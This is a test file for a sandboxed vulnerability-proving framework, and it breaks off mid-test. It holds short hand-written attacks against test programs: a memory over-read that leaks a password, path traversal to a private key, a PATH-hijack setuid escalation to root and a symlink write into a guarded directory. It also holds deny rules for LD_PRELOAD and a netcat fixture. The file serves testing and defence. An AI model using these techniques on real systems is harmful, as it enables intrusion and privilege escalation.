"""The environment a PoC is proved in (SPEC 11.10): what may be made up around the target, and that a leak only counts when
the attacker used what leaked. The attacks are written by hand; the same one has to fail on the build with the check."""
from __future__ import annotations

import ast
import copy
import json
import os
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest
from conftest import target

from vh.graph import explain
from vh.graph.edges import select
from vh.graph.state import Layout
from vh.jsonio import write_json
from vh.lab import server as lab
from vh.lab import trial
from vh.nodes import NodeContext, poc_rules, prove, scene
from vh.sandbox import docker, dockerfile, elf_user, envimage, leftovers, marker, route, shown

HEAD = """\
import hashlib, hmac, os, socket
def ask(data, port="SNITCH_PORT"):
    s = socket.create_connection((os.environ["SNITCH_HOST"], int(os.environ[port])), 5)
    s.settimeout(2)
    s.sendall(data)
    s.shutdown(socket.SHUT_WR)
    got = b""
    while len(got) < 100000:
        try:
            x = s.recv(65536)
        except OSError:
            break
        if not x:
            break
        got += x
    return got
def save(name, data):
    print(name, data)
    open("/out/" + name, "wb").write(data)
def open_lock(secret):
    s = socket.create_connection((os.environ["SNITCH_HOST"], int(os.environ["SNITCH_LOCK_PORT"])), 5)
    f = s.makefile("rwb")
    challenge = f.readline().strip()
    f.write(hmac.new(secret, challenge, hashlib.sha256).hexdigest().encode() + b"\\n")
    f.flush()
    return f.readline()
"""
VICTIM = HEAD + 'assert ask(b"SAVE %s %s" % (os.environ["SNITCH_SECRET"].encode(), os.environ["SNITCH_GOAL"].encode())) == b"saved\\n"\n'
OVERREAD = 'secret = ask(b"ECHO 90 hi")[64:80]\nsave("secret", secret)\n'
LOGIN = OVERREAD + 'save("goal", ask(b"SHOW " + secret))\n'
NORMAL = 'save("secret", ask(b"ECHO 2 hi"))\nsave("goal", ask(b"SHOW wrong"))\n'
CLIMB = 'secret = ask(b"../private/key\\n")\nsave("secret", secret)\nsave("goal", open_lock(secret))\n'
VISIT = 'save("secret", ask(b"index\\n"))\nsave("goal", open_lock(b"guess"))\n'
PEER = """\
import socket
s = socket.create_server(("127.0.0.1", 7000))
while True:
    s.accept()[0].close()
"""


def notes(**kw: Any) -> dict[str, Any]:
    return {"story": "s", "protected": "p", "conditions": [], "victim": {"code": VICTIM},
            "launch": {"argv": ["/target/leak_read"], "env": {}, "port": 4444, "ready": "port", "why": "w"}, **kw}


def files(**kw: Any) -> dict[str, Any]:
    return {"story": "s", "protected": "p", "conditions": ["c"], "lock": True,
            "launch": {"argv": ["/target/file_get"], "env": {}, "port": 4444, "ready": "port", "why": "w"},
            "peers": [{"port": 7000, "code": PEER, "why": "upstream"}],
            "files": [{"path": "/etc/file_get.conf", "text": "root=/srv/www upstream=7000\n"}, {"path": "/srv/www/index", "text": "hi"},
                      {"path": "/srv/private/key", "text": "{{SECRET}}", "mode": "600"}], **kw}


BUILT = Path()


class Case:
    """One path that waits for poc_writer, on a run directory that holds just what is read."""

    def __init__(self, tmp: Path, cfg: dict[str, Any], name: str, cwe: str = "CWE-125"):
        self.layout, self.rid, self.pid, self.cfg = Layout(tmp), "r20260101000000-000000", "p0001", copy.deepcopy(cfg)
        self.inner, t = f"/target/{name}", target(name)
        ho = {"target": {**{k: t[k] for k in ("arch", "bits", "endian", "format")},
                         "programs": [{"id": p["id"], "role": p["role"], "sandbox_path": self.inner} for p in t["programs"]]},
              "runner": {"target_path": self.inner}, "hypothesis": {"cwe": cwe}}
        write_json(self.layout.node_dir(self.rid, self.pid, "handoff", 1) / "out.json", {"body": ho})
        self.d = self.layout.node_dir(self.rid, self.pid, "poc_writer", 1)
        write_json(self.d / "in.json", {"task": {"runner": ho["runner"], "finding": ho}})
        write_json(self.layout.run_dir(self.rid) / "config.json", self.cfg)
        self.layout.work.mkdir(parents=True, exist_ok=True)
        (self.layout.work / "_env").symlink_to(BUILT / "_env")
        self.state = {"target": t, "current": {"path_id": self.pid}, "run_id": self.rid, "status": "awaiting_agent",
                      "pending": {"in": self.layout.rel(self.d / "in.json"), "dir": self.layout.rel(self.d), "attempt": 1, "agent": "poc_writer"}}

    def set(self, sc: dict[str, Any]) -> dict[str, Any]:
        sc = {**sc, "launch": {**sc["launch"], "argv": [self.inner, *sc["launch"]["argv"][1:]]}}
        return trial.set_scene(self.layout, self.state, sc)

    def normal_use(self, code: str, want: str = "values") -> None:
        """What the agent that does not know the finding handed in for this environment."""
        d = self.layout.node_dir(self.rid, self.pid, "normal_use", 1)
        sc = scene.in_force(self.layout, self.rid, self.pid)
        write_json(d / "in.json", {"task": {"identity": scene.identity(sc), "want": want}})
        write_json(d / "out.json", {"body": {"code": HEAD + code, "tried": [{"feature": "정상 명령", "result": "해 봄"}]}})

    def prove(self, trigger: str, benign: str, marker: str = "goal", normal: str | None = "try:\n    ask(b'?\\n')\nexcept OSError:\n    pass\n",
              channel: str = "tcp") -> dict[str, Any]:
        if normal is not None:
            self.normal_use(normal, scene.want(marker) or "")
        poc = {"marker_type": marker, "proves": "hypothesis", "explanation": "", "trigger": {"channel": channel, "code": HEAD + trigger},
               "benign": {"channel": channel, "code": HEAD + benign},
               "reach": {"shown": "여기까지", "further": [{"result": "더 큰 결과", "stopped_by": "이유"}]}}
        write_json(self.d / "out.json", {"body": poc})
        d = self.layout.node_dir(self.rid, self.pid, "prove", 1)
        d.mkdir(parents=True)
        return prove.run(NodeContext(self.layout, self.rid, self.state, self.cfg, self.pid, 1, d))


@pytest.fixture(scope="module", autouse=True)
def _built(tmp_path_factory):
    """Finished build steps, kept for all tests of this file and then removed."""
    global BUILT
    BUILT = tmp_path_factory.mktemp("built")
    (BUILT / "_env").mkdir()
    yield
    if envimage.stores(BUILT):
        leftovers.clean(BUILT, lambda _: True)


@pytest.fixture(autouse=True)
def _config(monkeypatch, cfg):
    monkeypatch.setattr(trial, "run_config", lambda *_: cfg)


# -- what may be made up ----------------------------------------------------------------------------------------------
RUNNER = {"target_path": "/target/leak_read"}


@pytest.mark.parametrize("change, says", [
    ({"files": [{"path": "/usr/lib/libc.so.6", "text": ""}]}, "belongs to the system"),
    ({"files": [{"path": "/etc/ld.so.preload", "text": "/x"}]}, "belongs to the system"),
    ({"files": [{"path": "/etc/../usr/bin/x", "text": ""}]}, "plain absolute path"),
    ({"files": [{"path": "/srv/x", "base64": "f0VMRg=="}]}, "compiled programs"),
    ({"launch": {**notes()["launch"], "env": {"LD_PRELOAD": "/srv/x"}}}, "not allowed"),
    ({"launch": {**notes()["launch"], "argv": ["/bin/sh"]}}, "argv[0] must be"),
    ({"peers": [{"port": 1, "code": "import os; os.environ['SNITCH_SECRET']", "why": "w"}]}, "neither SECRET nor GOAL"),
    ({"victim": {"code": VICTIM + "s = socket.create_server(('', 1))"}}, "not listen"),
    ({"lock": True}, "the lock holds GOAL"),
    ({"lock": True, "victim": {"code": "pass"}}, "nobody could open it"),
    ({"protected": None}, "protected"),
], ids=["system", "preload", "dots", "elf", "env", "shell", "peer", "listener", "two_goals", "no_secret", "no_reason"])
def test_refused(change, says):
    sc = {k: v for k, v in {**notes(), **change}.items() if v is not None}
    assert any(says in e for e in scene.errors(sc, RUNNER)), scene.errors(sc, RUNNER)


def test_accepted():
    assert scene.errors(notes(), RUNNER) == []
    assert scene.errors(files(), {"target_path": "/target/file_get"}) == []


def body(marker: str) -> dict[str, Any]:
    code = {"channel": "tcp", "code": "pass"}
    return {"marker_type": marker, "proves": "hypothesis", "trigger": code, "benign": code,
            "reach": {"shown": "s", "further": []}}


def test_poc_must_fit_its_environment():
    plain = {k: v for k, v in notes().items() if k not in ("victim", "protected")}
    assert "set_scene" in poc_rules.errors(body("goal"), RUNNER, None)[0]
    assert poc_rules.errors(body("goal"), RUNNER, notes()) == []
    assert any("needs GOAL" in e for e in poc_rules.errors(body("goal"), RUNNER, plain))
    assert poc_rules.errors(body("crash"), RUNNER, plain, "CWE-476") == []
    assert any("can do more" in e for e in poc_rules.errors(body("crash"), RUNNER, plain, "CWE-787"))
    assert any("SNITCH_NONCE" in e for e in poc_rules.errors(body("pc_control"), RUNNER, plain))


# -- the verdict ------------------------------------------------------------------------------------------------------
def ev(i: int, secret: bool = False, goal: bool = False, **kw: Any) -> dict[str, Any]:
    return {"nonce": f"0000000{i}", "crash": None, "poc": {"exit": 0}, "config_check": {"inner_sees_marker": False, "inner_binds_marker": False},
            "loot": {"secret": "s", "goal": "g", "got_secret": secret, "got_goal": goal}, **kw}


@pytest.mark.parametrize("t1, t2, ben, verdict", [
    ((True, True), (True, True), {}, "confirmed"),
    ((False, True), (False, True), {}, "confirmed"),                         # past the check without the secret
    ((True, False), (True, False), {}, "danger_possible"),                   # leaked, but nothing was opened with it
    ((True, True), (False, False), {}, "failed"),                            # once only
    ((True, True), (True, True), {"secret": True}, "failed"),                # normal use gives it away too
    ((True, True), (True, True), {"goal": True}, "danger_possible"),
    ((True, True), (True, True), {"poc": {"exit": 1}}, "danger_possible"),   # the normal use never got through
], ids=["used", "bypass", "leak_only", "once", "secret_is_public", "goal_is_public", "no_comparison"])
def test_judge_goal(t1, t2, ben, verdict):
    assert prove.judge([ev(1, *t1), ev(2, *t2)], ev(3, **ben), "goal", bits=64, endian="le")["verdict"] == verdict


def test_shown_crash_is_not_tried_again(cfg):
    cfg["graph"]["stages"] = False  # with it the Orchestrator decides
    dead = {"signal": "SIGSEGV", "pc": 0x401000, "insn": "mov (%rax),%eax", "fault_addr": 0, "maps": []}

    def edge(kind: str, ben: dict[str, Any]) -> str:
        j = prove.judge([ev(1, crash=dead), ev(2, crash=dead)], ev(3, **ben), kind, bits=64, endian="le")
        assert j["verdict"] == "crash_only"
        return select({"current": {"attempt": {"prove": 1}}}, "prove", j, cfg).dst

    assert edge("crash", {}) == "recorder"
    assert edge("crash", {"crash": dead}) == "poc_writer"
    assert edge("pc_control", {}) == "poc_writer"


GOT = ev(1, True, True), ev(2, True, True)


@pytest.mark.parametrize("normal, verdict, danger", [
    ("held", "confirmed", None), ("reached", "failed", None), ("unchecked", "danger_possible", ["not_compared"])])
def test_normal_use_decides(normal, verdict, danger):
    j = prove.judge([*GOT], ev(3), "goal", bits=64, endian="le", normal=normal)
    assert (j["verdict"], j.get("danger")) == (verdict, danger)


def test_other_damage_stands_when_normal_use_gets_the_value():
    bad = {"signal": "SIGABRT"}
    runs = [ev(i, True, True, crash=bad, stderr_tail="free(): invalid pointer") for i in (1, 2)]
    j = prove.judge(runs, ev(3), "goal", bits=64, endian="le", normal="reached")
    assert (j["verdict"], j["danger"]) == ("danger_possible", ["heap_corrupted"])


@pytest.mark.parametrize("text, base, other, ok", [
    ("0x7f0000001010", 0x7F0000001000, 0x7F1000001000, True),
    ("0x7f0000001010", 0x7F0000001000, 0x7F0000001000, False),   # the same place in both runs: known without reading
    ("0x401010", 0x401000, 0x501000, False),                     # a fixed program and the heap behind it
    ("0x7e0000001010", 0x7F0000001000, 0x7F1000001000, False),   # nothing there
    ("no", 0x7F0000001000, 0x7F1000001000, False),
], ids=["leaked", "fixed", "low", "unmapped", "no_number"])
def test_judge_address(text, base, other, ok):
    def run(i: int, at: int) -> dict[str, Any]:
        maps = [[at, at + 0x2000, "rw-p", "[heap]"]]
        a = hex(int(text, 16) - base + at) if text != "no" else text
        return {**ev(i), "maps": maps, "loot": {"address": marker.address(a.encode(), maps)}}
    j = prove.judge([run(1, base), run(2, other)], ev(3), "mem_read", bits=64, endian="le", normal="held")
    assert (j["verdict"] == "confirmed") is ok


def test_what_is_shown_is_what_was_sent():
    values = {"SECRET": "0123456789abcdef", "GOAL": "goal-fedcba9876543210"}
    log = b"".join(b"%d %s\n" % (n, d.hex().encode()) for n, d in [(1, b"SET \0k 01234"), (2, b"x"), (1, b"56789abcdef 89abcdef")]) + b"2 7"
    a, b = shown.victim(log, values)
    assert a == b"SET \0k {{SECRET}} {{SECRET (part)}}" and b == b"x"
    assert shown.excerpt(a) == {"bytes": len(a), "hidden": 1, "parts": ["SET <00>k {{SECRET}} {{SECRET (part)}}"]}
    assert ast.literal_eval(shown.literals(a)[0]) == a and "\\x00k" in shown.literals(a)[0]
    far = shown.excerpt(b"a" * 5000 + b"\0key {{SECRET}}")
    assert "<00>key {{SECRET}}" in far["parts"][0] and far["hidden"] == 1


def test_comparison_comes_before_the_proof(tmp_path, cfg, monkeypatch):
    """Once for every environment, and without a word about the finding."""
    from vh.graph import runner
    from vh.nodes import bundles
    case = Case(tmp_path, cfg, "leak_read")
    monkeypatch.setattr(runner, "run_config", lambda *_: cfg)
    monkeypatch.setattr(bundles, "_program_hints", lambda *_: {})
    write_json(case.d / "scene.json", notes(story="ECHO overreads", conditions=["overread"]))
    poc = {**body("goal"), "explanation": "overread"}
    write_json(case.d / "out.json", {"body": poc})
    write_json(case.d / "victim_sent.json", [["b'SET \\x01k {{SECRET}}'"]])

    def after(node: str, b: dict[str, Any]) -> str:
        facts = runner._commit_facts(case.layout, case.state, node, {"body": b, "attempt": 1}, cfg) or {}
        return select(case.state, node, {**b, "_vh": facts}, cfg).dst

    assert after("poc_writer", poc) == "normal_use" and after("poc_writer", body("pc_control")) == "prove"
    case.state["current"]["feedback"] = {"from": "prove", "items": ["overread"]}
    out = case.layout.node_dir(case.rid, case.pid, "normal_use", 1) / "out.json"
    inj = bundles.build(case.layout, case.state, "normal_use", 1, out, cfg)
    assert "overread" not in json.dumps(inj) and VICTIM == inj["task"]["environment"]["victim"]["code"]
    assert ast.literal_eval(inj["task"]["victim_sent"][0][0]) == b"SET \x01k {{SECRET}}"
    write_json(out.parent / "in.json", inj)
    assert after("poc_writer", poc) == "normal_use"  # begun, not handed in
    write_json(out, {"body": {}})
    assert after("poc_writer", poc) == "prove"
    write_json(case.d / "scene.json", notes(launch={**notes()["launch"], "argv": ["/target/leak_read", "-x"]}))
    assert after("poc_writer", poc) == "normal_use"
    cfg["graph"].pop("normal_use")
    assert after("poc_writer", poc) == "prove"  # a run from before
    assert select(case.state, "normal_use", {"commit_failed": True}, cfg).dst == "prove"


def test_agent_that_compares_gets_a_lab_of_its_own(tmp_path, cfg):
    case = Case(tmp_path, cfg, "leak_read")
    mine = lab.box_for(case.layout, case.state).home
    case.state["pending"]["agent"] = "normal_use"
    assert lab.box_for(case.layout, case.state).home != mine


# -- in containers ----------------------------------------------------------------------------------------------------
@pytest.mark.parametrize("name, sc, trigger, benign, verdict", [
    pytest.param("leak_read", notes(), LOGIN, NORMAL, "confirmed", id="password_opens_the_note"),
    pytest.param("leak_read_fixed", notes(), LOGIN, NORMAL, "failed", id="password_fixed"),
    pytest.param("leak_read", notes(), OVERREAD, NORMAL, "danger_possible", id="password_unused"),
    pytest.param("file_get", files(), CLIMB, VISIT, "confirmed", id="key_opens_the_lock"),
    pytest.param("file_get_fixed", files(), CLIMB, VISIT, "failed", id="key_fixed"),
    pytest.param("file_get", files(), CLIMB, CLIMB, "failed", id="key_for_everyone"),
])
@pytest.mark.docker
@pytest.mark.timeout(300)
def test_scenario(tmp_path, cfg, name, sc, trigger, benign, verdict):
    case = Case(tmp_path, cfg, name)
    got = case.set(sc)
    assert got.get("ok"), got
    out = case.prove(trigger, benign)
    assert out["verdict"] == verdict, out["summary"]
    assert len({r["planted"]["secret"] for r in out["runs"]}) == 3
    text = explain._proof(verdict, out, {"explanation": "", "launch": None})[0]
    assert ("### 공격이 가져온 것" in text) == (verdict != "failed" or trigger == benign)


STORE = {**notes(), "lock": True, "launch": {**notes()["launch"], "argv": ["/target/open_store"]},
         "victim": {"code": HEAD + 'assert ask(b"SET \\x01" + os.urandom(4).hex().encode() + b" " + os.environ["SNITCH_SECRET"].encode()) == b"stored\\n"\n'}}
TAKE = 'secret = ask(b"ECHO 104 hi")[88:104]\nsave("secret", secret)\nsave("goal", open_lock(secret))\n'
LISTED = 'print(ask(b"LIST"))\nsave("secret", b"none")\n'
NAMED = """\
import json
for sent in json.load(open("/poc/victim.json")):
    key = bytes.fromhex(sent).split()[1]
    save("secret", ask(b"GET " + key))
"""
POINTER = 'save("address", hex(int.from_bytes(ask(b"ECHO 136 hi")[128:136], "little")).encode())\n'


@pytest.mark.parametrize("name, attack, kind, normal, verdict, result", [
    ("open_store", TAKE, "goal", NAMED, "failed", "reached"),       # the key was only hidden from LIST
    ("open_store", TAKE, "goal", LISTED, "confirmed", "held"),      # what a careless comparison misses, the human sees below
    ("open_store", TAKE, "goal", "pass", "danger_possible", "unchecked"),
    ("open_store", TAKE, "goal", "ask(b'x', 'SNITCH_LOCK_PORT')", "danger_possible", "unchecked"),
    ("open_store", TAKE, "goal", "raise SystemExit(3)", "danger_possible", "unchecked"),
    ("open_store", TAKE, "goal", None, "danger_possible", "unchecked"),
    ("open_store", POINTER, "mem_read", NAMED, "confirmed", "held"),
    ("open_store", POINTER, "mem_read", POINTER, "failed", "reached"),
    ("open_store_fixed", POINTER, "mem_read", NAMED, "failed", None),
], ids=["by_name", "by_list", "nothing", "only_the_lock", "broken", "missing", "address", "address_for_everyone", "address_fixed"])
@pytest.mark.docker
@pytest.mark.timeout(300)
def test_target_that_keeps_nobody_apart(tmp_path, cfg, name, attack, kind, normal, verdict, result):
    case = Case(tmp_path, cfg, name)
    got = case.set(STORE)
    assert got.get("ok"), got
    assert ast.literal_eval(scene.victim_sent(case.layout, case.rid, case.pid)[0][0]).startswith(b"SET \x01")
    out = case.prove(attack, 'print(ask(b"LIST"))\n', kind, normal)
    assert (out["verdict"], (out.get("normal_use") or {}).get("result")) == (verdict, result), out["summary"]
    lines, warn = explain._proof(verdict, out, {"explanation": "", "launch": None}, {"rejected": ["plain keys: LIST shows them"]})
    text = "\n".join(lines)
    assert any(w.startswith("normal use:") for w in out["summary"]["warnings"]) is bool(result)
    assert "SET <01>" in text and "{{SECRET}}" in text and "plain keys: LIST shows them" in text
    assert any("보이지 않는 글자" in w for w in warn)


@pytest.mark.docker
@pytest.mark.timeout(300)
@pytest.mark.parametrize("name, change, says", [
    ("file_get", {"files": files()["files"][1:]}, "cannot read /etc/file_get.conf"),  # what stopped pppd
    ("file_get", {"peers": []}, "cannot reach upstream"),
    ("leak_read", {"victim": {"code": VICTIM + "raise SystemExit(4)"}}, "victim_failed"),
    ("leak_read", {"files": [{"path": "/target/leak_read", "text": "#!/bin/sh\n", "mode": "755"}]}, "not the analysed one"),
], ids=["no_configuration", "no_peer", "victim_fails", "other_program"])
def test_environment_that_does_not_work_is_not_kept(tmp_path, cfg, name, change, says):
    case = Case(tmp_path, cfg, name)
    got = case.set({**(files() if name == "file_get" else notes()), **change})
    assert got["ok"] is False and says in json.dumps(got), got
    assert not (case.d / "scene.json").exists()


# -- an environment of its own ------------------------------------------------------------------------------------------
SYSTEM = """\
FROM ubuntu:22.04
RUN apt-get update \\
 && apt-get install -y --no-install-recommends libyaml-0-2
RUN mkdir -p /srv/www /srv/private && echo hi > /srv/www/index
COPY <<EOF /etc/file_get.conf
root=/srv/www upstream=7000
EOF
USER root
"""
SERVICE = {"port": 7000, "dockerfile": "FROM busybox:1.36\n", "command": ["/bin/nc", "-lk", "-p", "7000", "-e", "/bin/true"], "why": "upstream"}


def system(text: str = SYSTEM, **kw: Any) -> dict[str, Any]:
    return files(dockerfile=text, peers=[SERVICE], files=files()["files"][2:], **kw)


@pytest.mark.parametrize("text, says", [
    ("RUN true\n", "must be FROM"),
    ("FROM someone/image\n", "official images"),
    ("FROM ghcr.io/x\n", "official images"),
    ("FROM debian:11 AS a\n", "official images"),
    ("FROM debian:11\nFROM debian:12\n", "one stage"),
    ("FROM debian:11\nCOPY a /b\n", "no build folder"),
    ("FROM debian:11\nADD https://x /b\n", "ADD is not available"),
    ("FROM debian:11\nCMD x\n", "the start command is launch"),
    ("FROM debian:11\nRUN --mount=type=bind,source=/,target=/h ls\n", "no options"),
    ("FROM debian:11\nENV LD_PRELOAD=/x.so\n", "not allowed"),
    ("FROM debian:11\nRUN echo {{SECRET}} > /k\n", "SECRET and GOAL do not"),
    ("FROM debian:11\nCOPY <<EOF /x\na\n", "never closed"),
], ids=["no_from", "user_image", "registry", "stage", "two_stages", "copy", "add", "cmd", "mount", "preload", "secret", "open_heredoc"])
def test_dockerfile_refused(text, says):
    got = scene.errors(system(text), {"target_path": "/target/file_get"})
    assert any(says in e for e in got), got


def test_dockerfile_read():
    assert scene.errors(system(), {"target_path": "/target/file_get"}) == []
    p = dockerfile.parse(SYSTEM)
    assert [s.kind for s in p.steps] == ["RUN", "RUN", "COPY", "USER"]
    assert [s.packages_only for s in p.steps] == [True, False, False, False]
    assert p.steps[2].data == "root=/srv/www upstream=7000\n"
    assert dockerfile.parse("from debian:9\nENV A=1 B=\"x y\"\nENV C $A/z\nRUN <<E\nset -e\nls\nE").steps[1].env == {"C": "1/z"}
    assert scene.errors(system(), {"target_path": "/target/file_get", "arch": "arm32le"})


@pytest.mark.parametrize("script, only", [
    ("apt-get update && DEBIAN_FRONTEND=noninteractive apt-get install -y zlib1g > /dev/null 2>&1; rm -rf /var/lib/apt/lists/*", True),
    ("apk add --no-cache zlib", True),
    ("apt-get install -y ./own.deb", False),
    ("apt-get install -y gcc && gcc -shared -o /usr/lib/libz.so.1 /x.c", False),
    ("apt-get install -y $(cat /x)", False),
    ("echo x > /usr/lib/libz.so.1", False),
    ("apt-get -o DPkg::Post-Invoke::=/opt/x install -y zlib1g", False),
    ("PATH=/opt/bin apt-get install -y zlib1g", False),
])
def test_what_comes_from_the_distribution(script, only):
    assert dockerfile.packages_only(script) is only


def test_code_of_the_environment_leaves_no_marker():
    run = {"exec": "/usr/bin/dash", "argv": ["/bin/sh", "/opt/notify", "00000001"]}
    ev1 = {"commands": [run], "env_error": None}
    elf_user.own_work(ev1, {"built": {"made": ["/opt/notify"]}}, ["/usr/lib/libc.so.6"])
    assert not marker.by_command(ev1, "00000001") and "launch_error" not in ev1
    elf_user.own_work(ev1, {"built": {"made": ["/usr/lib/libc.so.6"]}}, ["/usr/lib/libc.so.6"])
    assert ev1["launch_error"]["reason"] == "own_library_in_the_target"


@pytest.mark.docker
@pytest.mark.network
@pytest.mark.timeout(900)
@pytest.mark.parametrize("name, verdict", [("root_get", "confirmed"), ("root_get_fixed", "failed")])
def test_system_made_for_the_finding(tmp_path, cfg, name, verdict, monkeypatch):
    """What the one fixed image could not offer: another release, a library from a package, root, a real service beside it."""
    case = Case(tmp_path, cfg, name)
    assert "must be root" in json.dumps(case.set(files()))
    got = case.set(system())
    assert got.get("ok"), got
    built = json.loads((case.d / "scene.json").read_text())["built"]
    assert (built["base"], built["uid"]) == ("ubuntu:22.04", 0) and "/etc/file_get.conf" in built["made"]
    monkeypatch.setattr(lab, "active_run", lambda _: case.rid)
    monkeypatch.setattr(lab, "load", lambda *_: case.state)
    monkeypatch.setattr(lab, "run_config", lambda *_: cfg)
    box, *_ = lab.open_lab(case.layout)
    m = docker.DockerMachine(box)
    try:  # the lab is the same system, with vh's tools added to it
        r = m.run("cat /etc/os-release /etc/file_get.conf; id -u; gdb -batch -ex 'info functions main' $TARGET; python3 -c 'print(6*7)'", 60, 9000)
    finally:
        m.close()
    assert all(x in r["output"] for x in ("22.04", "upstream=7000", "\n0\n", "main", "42")), r["output"]
    out = case.prove(CLIMB, VISIT)
    assert out["verdict"] == verdict, out["summary"]
    text = "\n".join(explain._proof(verdict, out, {"explanation": "", "launch": None})[0])
    assert "> FROM ubuntu:22.04" in text and "> FROM busybox:1.36" in text


@pytest.mark.docker
@pytest.mark.network
@pytest.mark.timeout(900)
@pytest.mark.parametrize("change, says", [
    (("apt-get install -y", "apt-get install -y no-such-package"), "Unable to locate package"),
    (("USER root", "RUN cp /usr/lib/x86_64-linux-gnu/libyaml-0.so.2 /x && cat /x > /usr/lib/x86_64-linux-gnu/libyaml-0.so.2.0.6\nUSER root"),
     "own_library_in_the_target"),
    (("USER root", "RUN perl -e 'use IO::Socket::INET; IO::Socket::INET->new(PeerAddr => \"1.1.1.1:80\", Timeout => 3) or die \"no way out\"'"), "no way out"),
], ids=["unknown_package", "swapped_library", "outside"])
def test_image_that_does_not_work_is_explained(tmp_path, cfg, change, says):
    case = Case(tmp_path, cfg, "root_get")
    got = case.set(system(SYSTEM.replace(*change)))
    assert got["ok"] is False and says in json.dumps(got), got


# -- an attacker with an account on the target's system ----------------------------------------------------------------
ACCOUNT = "FROM ubuntu:22.04\nRUN useradd -m -u 2001 mallory && mkdir -m 777 -p /var/spool/tidy && mkdir -p /etc/rules.d\nUSER root\n"
LOCAL_RUNNER = {"target_path": "/target/run_as"}


def local(name: str = "run_as", text: str = ACCOUNT, **kw: Any) -> dict[str, Any]:
    return {"story": "s", "protected": "p", "conditions": [], "dockerfile": text, "launch": {"argv": [f"/target/{name}"], "env": {}, "ready": "delay", "why": "w"},
            "local": {"user": "mallory", "start": "attacker", "install": {"owner": "root", "mode": "4755"}}, **kw}


def nightly(name: str = "tidy") -> dict[str, Any]:
    return local(name, local={"user": "mallory", "start": "meanwhile"}, guarded=["/etc/rules.d"])


RUN_AS = """\
import subprocess
os.mkdir("bin")
with open("bin/df", "w") as f:
    f.write("#!/bin/sh\\n%s\\n")
os.chmod("bin/df", 0o755)
subprocess.run([os.environ["SNITCH_TARGET"]], env={**os.environ, "PATH": os.getcwd() + "/bin:/usr/bin:/bin"})
"""
BECOME_ROOT = RUN_AS % "/snitch/prove $SNITCH_NONCE"
READ_GOAL = RUN_AS % "cat /root/goal > /out/goal"
RUN_IT = 'import subprocess\nsubprocess.run([os.environ["SNITCH_TARGET"]], check=True)\n'
OWN_SHELL = 'import subprocess\nsubprocess.run(["/bin/rootsh", "-p", "-c", "setpriv --reuid 0 --regid 0 --clear-groups /snitch/prove $SNITCH_NONCE"])\n'
LINK = """\
import time
%s
with open("/var/spool/tidy/note", "w") as f:
    f.write("allow " + os.environ["SNITCH_NONCE"])
open("/out/ready", "w").close()
while not os.path.exists("/out/done"):
    time.sleep(0.05)
"""
OVER_THE_LINK, PLAIN_NOTE = LINK % 'os.symlink("/etc/rules.d/mine", "/var/spool/tidy/log")', LINK % ""


@pytest.mark.parametrize("change, says", [
    ({"dockerfile": None}, "needs a dockerfile"),
    ({"local": {"user": "mallory", "start": "attacker"}}, "local/install"),
    ({"local": {"user": "mallory", "start": "service", "install": {"owner": "root", "mode": "4755"}}}, "only for a program that the attacker starts"),
    ({"protected": None}, "protected"),
    ({"guarded": ["/tmp/x"]}, "guarded"),
], ids=["no_system", "no_rights", "both", "no_reason", "temporary"])
def test_local_refused(change, says):
    sc = {k: v for k, v in {**local(), **change}.items() if v is not None}
    assert any(says in e for e in scene.errors(sc, LOCAL_RUNNER)), scene.errors(sc, LOCAL_RUNNER)


def test_local_poc_must_fit():
    here = {"channel": "local", "code": "SNITCH_NONCE"}
    good = {**body("rights"), "trigger": here, "benign": here}
    assert scene.errors(local(), LOCAL_RUNNER) == [] and poc_rules.errors(good, LOCAL_RUNNER, local()) == []
    assert any("needs `guarded`" in e for e in poc_rules.errors({**good, "marker_type": "change"}, LOCAL_RUNNER, local()))
    assert any("nothing is traced" in e for e in poc_rules.errors({**good, "marker_type": "cmd_exec"}, LOCAL_RUNNER, local()))
    assert any("needs an environment with `local`" in e for e in poc_rules.errors(body("rights"), RUNNER, notes()))
    assert any(e.startswith("reach") for e in poc_rules.errors({k: v for k, v in good.items() if k != "reach"}, LOCAL_RUNNER, local()))


def test_the_target_itself_is_no_gain():
    def door(**kw: Any) -> dict[str, Any]:
        return {"attacker": {"uid": 2001, "gid": 2001}, "launch_used": {"argv": ["/target/x"]}, "door": [{"exec": "/bin/dash", "uid": 0, "gid": 0, **kw}]}
    assert marker.gained(door()) and marker.gained(door(uid=2001))  # another group is a gain too
    assert not marker.gained(door(uid=2001, gid=2001)) and not marker.gained(door(exec="/target/x")) and not marker.gained(door(made=True))


def test_what_stopped_it_is_on_record(tmp_path):
    from vh.lab import calls

    (tmp_path / "lab_log.jsonl").write_text('{"tool": "sh"}\n{"tool": "try_poc", "errors": []}\n{"tool": "try_poc"}\n')
    reach = {"shown": "jump", "further": [{"result": "a command", "stopped_by": "address space layout"}], "budget": calls.budget(tmp_path, {"poc_calls": 2})}
    assert reach["budget"] == {"used": 2, "of": 2, "spent": True}
    said = " ".join(prove.reach_says(reach, {"verdict": "danger_possible", "danger": ["execution_controlled"]}))
    assert "a step" in said and "address space layout" in said and "limit of 2" in said
    assert "2번" in "\n".join(explain._reach(reach))


@pytest.mark.docker
@pytest.mark.network
@pytest.mark.timeout(900)
@pytest.mark.parametrize("name, sc, kind, attack, benign, verdict", [
    ("run_as", local(), "rights", BECOME_ROOT, RUN_IT, "confirmed"),
    ("run_as_fixed", local("run_as_fixed"), "rights", BECOME_ROOT, RUN_IT, "failed"),
    ("run_as", local(files=[{"path": "/root/goal", "text": "{{GOAL}}", "mode": "600"}]), "goal", READ_GOAL, RUN_IT, "confirmed"),
    ("run_as", local(text=ACCOUNT + "RUN cp /bin/bash /bin/rootsh && chmod 4755 /bin/rootsh\n"), "rights", OWN_SHELL, RUN_IT, "failed"),
    ("tidy", nightly(), "change", OVER_THE_LINK, PLAIN_NOTE, "confirmed"),
    ("tidy_fixed", nightly("tidy_fixed"), "change", OVER_THE_LINK, PLAIN_NOTE, "failed"),
    ("leak_read", notes(dockerfile=ACCOUNT, local={"user": "mallory", "start": "service"}), "goal", LOGIN, NORMAL, "confirmed"),
], ids=["root", "root_fixed", "root_only_file", "the_system_gives_it_away", "link", "link_fixed", "service"])
def test_more_rights(tmp_path, cfg, name, sc, kind, attack, benign, verdict):
    case = Case(tmp_path, cfg, name)
    got = case.set(sc)
    assert got.get("ok"), got
    out = case.prove(attack, benign, kind, normal=benign, channel="local")
    assert out["verdict"] == verdict, json.dumps(out["summary"], indent=1)
    text = "\n".join(explain._proof(verdict, out, {"explanation": "", "launch": None})[0])
    assert "막은 것: 이유" in text
    if verdict == "confirmed":
